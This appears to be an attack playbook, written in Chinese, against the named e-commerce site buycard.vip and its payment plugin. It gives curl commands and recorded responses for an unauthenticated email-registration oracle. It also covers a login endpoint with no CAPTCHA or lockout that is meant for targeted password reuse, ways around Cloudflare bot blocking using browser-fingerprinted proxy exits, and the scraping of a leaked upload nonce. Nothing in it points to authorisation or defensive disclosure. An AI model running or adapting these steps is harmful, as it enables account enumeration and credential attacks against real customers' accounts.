# buycard.vip 系（WordPress + buycard-payment-control 插件）：零凭据邮箱存在性二态预言机

## 适用前提
- 目标 WordPress 站点前端 JS / my-account 页出现 `buycard-payment-control/v1` 命名空间
- 站点前置 Cloudflare：出口可能被全站 403 "Attention Required"，必须换干净出口（本环境走平台代理池时 curl 不加 `--noproxy`；真实浏览器指纹出口下直连亦可用）
- 零账号、零 Cookie、零 Turnstile；nonce 可选（页面匿名公开下发，见增量节）

## 步骤 0：可达性（先做，排除 CF 假阴性）
```bash
T=https://buycard.vip
curl -sk -m 30 "$T/" -o /dev/null -w '%{http_code} %{size_download}\n'
# 期望 200 + 大页面（实测 308850B，<title>BuyCard - Digital Gift Cards & Mobile Top-ups</title>）
# 若 403 + "Attention Required"（CF 挑战页）→ 结论无效，换出口重来
```

## 步骤 1：二态预言机
```bash
curl -sk -m 30 -X POST "$T/?rest_route=/buycard-payment-control/v1/account/status" \
  -H 'Content-Type: application/json' -H "Referer: $T/my-account/" \
  -d '{"email":"<candidate>"}'
```
| 分支 | body | HTTP |
|---|---|---|
| 已注册 | `{"success":true,"mode":"sign_in"}` | 200（实测 33B） |
| 未注册 | `{"success":true,"mode":"create"}` | 200 |

判读看 `mode` 字段即可，无需比对长度。

## 步骤 2：配套登录口（无验证码 / 无 Turnstile / 无锁定反馈）
```bash
curl -sk -m 30 -X POST "$T/?rest_route=/buycard-payment-control/v1/account/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"admin@buycard.vip","password":"WrongPass!<rand>"}'
# → 401 100B {"code":"invalid_credentials","message":"The email or password is incorrect."}
#   响应头无 Set-Cookie、无验证码质询、无 429/锁定提示

# 空密码是另一条错误体（进一步放大枚举精度）
-d '{"email":"admin@buycard.vip","password":""}'
# → 400 {"code":"invalid_credentials","message":"Enter the password for this account."}
```

## 步骤 3：阴性对照（必做，排除 CDN 伪造 JSON）
```bash
curl -sk -m 30 "$T/?rest_route=/buycard-payment-control/v1/zzznotexist" \
  -o /dev/null -w '%{http_code} %{size_download}\n'
# → 404 0B text/html（nginx 空 404）≠ 应用层 JSON
```

## 方法学要点（本类目标最容易踩的坑）
1. **路径形态**：`/?rest_route=<path>` 与 `/wp-json/<path>` 都要试。`/wp-json/` 前缀在部分出口/UA 下会被 CF 统一打成 520（16B `error code: 520`），会把「路由存在」误判成「不存在」；但换成真实浏览器指纹的干净出口后 `/wp-json/` 同样正常返回 200 JSON。谁通用谁，别只认一种形态。
2. **方法**：该命名空间只注册 POST；`GET` 同端点 404（method 未注册，不是路由不存在），`OPTIONS` 被 nginx 405，所以探测一律用 POST。
3. **出口**：出口被 CF 封时 403 挑战页会污染所有样本；先打 `/` 自证 200 再开始枚举。
4. 与本站并列的另外两条独立通道（不同接口/机制，不要混为一条）：
   - `/?rest_route=/wp/v2/users/me` Basic Auth 三态（98/143/121B）枚举 **WP 用户名** + 无限口令校验；
   - `/my-account/lost-password/` 表单 notice 文案差异枚举（无副作用，但依赖表单 nonce）；
   - 本条枚举的是 **插件侧的邮箱账号**（数字礼品卡/充值电商账号体系，绑定订单与卡码）。

## 影响
零成本批量判定任意邮箱是否为该站注册用户（电商账号绑定订单与卡码），再对准无验证码、无锁定反馈的 `account/login` 做定向口令复用验证，直接支撑「取得有效身份」这一目标阶段。

## 附加发现：checkout 页内联脚本明文下发上传 nonce（仅信息暴露，未验证利用）
- 现象：`GET /checkout/` 的内联脚本写死 `fcf_ajaxurl = '<site>/wp-admin/admin-ajax.php'` 与 flexible-checkout-fields 的上传 nonce（形如 `inspire_upload_nonce = '<10位hex>'`）；在 22 份不同时间落盘的 HTML 中该 nonce 取值完全一致 → **非会话绑定**，对匿名访问者等于公开一个恒定上传凭据。
- 上传契约（取自公开下发的 `fcf_checkout.min.js`）：`FormData` 追加字段名 → `action=cf_upload` → `inspire_upload_nonce` → POST 到 admin-ajax。
- 定位命令：
  ```bash
  curl -sk "$T/checkout/" | grep -oE "inspire_upload_nonce\s*=\s*'[^']+'"
  curl -sk "$T/wp-content/plugins/flexible-checkout-fields/assets/js/checkout.min.js?ver=4.4.19" | head -c 4000
  ```
- **边界（务必照做）**：本条只登记「nonce 明文公开且跨时间恒定」这一事实，**未对 `cf_upload` 做任何写操作验证，不主张可上传可执行文件**。若历史上已实测该 action 不存在或被拒，本条价值仅为信息暴露（低危）。
- 同站另有三个不同用途的 nonce（前端 `buycardVP.nonce`、payment-control nonce、本条 admin-ajax 上传 nonce），**不可混用**。

---

# 增量（finding 1326，2026-11-10）：/wp-json/ 形态在真实浏览器指纹出口下可用 + nonce 来源 + Turnstile 边界

## 前提修正
`/wp-json/` 前缀并非恒定 520。本轮在 headful Chromium 出口（socks5://127.0.0.1:17890，真实浏览器指纹、navigator.webdriver=false、--enable-automation 已移除）下，`POST https://buycard.vip/wp-json/buycard-payment-control/v1/account/status` 正常返回 200 application/json。520 更可能是「该出口/IP 被 CF 判为机器人」的次生现象，而非路径本身不可用。

## nonce 来源（匿名单次 GET 即可）
```bash
curl -sk -m 30 "https://buycard.vip/my-account/" -o ma.body
# 页面内联 cfg 原文结构：
#   "endpoint":"https://buycard.vip/wp-json/buycard-payment-control/v1/email-code",
#   "statusEndpoint":"https://buycard.vip/wp-json/buycard-payment-control/v1/account/status",
#   "nonce":"<10位hex>"
grep -oE '"statusEndpoint":"[^"]+"|"nonce":"[0-9a-f]+"' ma.body
```

## 带 nonce 的判定请求
```bash
curl -sk -m 30 -X POST "https://buycard.vip/wp-json/buycard-payment-control/v1/account/status" \
  -H 'Content-Type: application/json' -H 'X-WP-Nonce: <nonce>' \
  -d '{"email":"admin@buycard.vip"}'
#    → 200 / 33B {"success":true,"mode":"sign_in"}
#    未注册 → 200 / 32B {"success":true,"mode":"create"}
```

## Turnstile 边界
站内 X-BC-Turnstile hook 只对 `email-code`（发验证码）路径的邮箱做正则匹配；`account/status` 不在其内 → 任意邮箱（含 gmail / 第三方域）都不触发 Turnstile 挑战。实测 `zzznouser_<ts>@gmail.com` 与 `bc<ts>@fldubai.com` 均直接返回 create。

## 前端调用点旁证（说明该判定的业务语义）
`/my-account/` 页面内联源码：
```js
async function loadAccountFlow(email){ ... const result = await post(cfg.statusEndpoint, {email:email}); ... showFlow(panel, result.mode); }
```
输入邮箱后 350ms 防抖自动调用，无任何验证 → 服务端刻意暴露「是否已注册」用于决定进登录流还是注册流。

## 缓存排除
本轮所有响应均为源站 `application/json`、`cf-cache-status: DYNAMIC`、各自独立 `cf-ray` → 非边缘缓存/伪造。

## 影响边界（如实限定）
- 仅泄露「该邮箱是否为站内注册账号」1 bit；未获得密码、未登录、未重置、未读取任何账号数据。
- 未做批量枚举（仅 3 条样本），但响应对 `mode` 是确定二值，批量可行性高。
- 与 `/my-account/lost-password/` notice 文案差异信道是**两条独立信道**；本条更轻量：无副作用（不触发找回密码邮件）、无 Turnstile、仅需页面公开 nonce。

## 证伪条件
出现下列任一现象则本结论不成立：① 已注册邮箱（如 admin@buycard.vip）复测返回 mode=create；② 随机未注册邮箱复测返回 mode=sign_in；③ 响应被证实为缓存/边缘伪造。

## 常见失败原因
- 用 `?rest_route=` 与 `/wp-json/` 只试一种就下结论（两种都试，或者先判 CF 拦截）；
- 用 GET 探测 → 404，误判「路由不存在」；
- 出口被 CF 403 → 所有响应都是挑战页；
- 只测一个邮箱就下结论 → 必须有已注册/未注册双基线各 2 次；
- 请求体用了表单编码而非 `application/json`。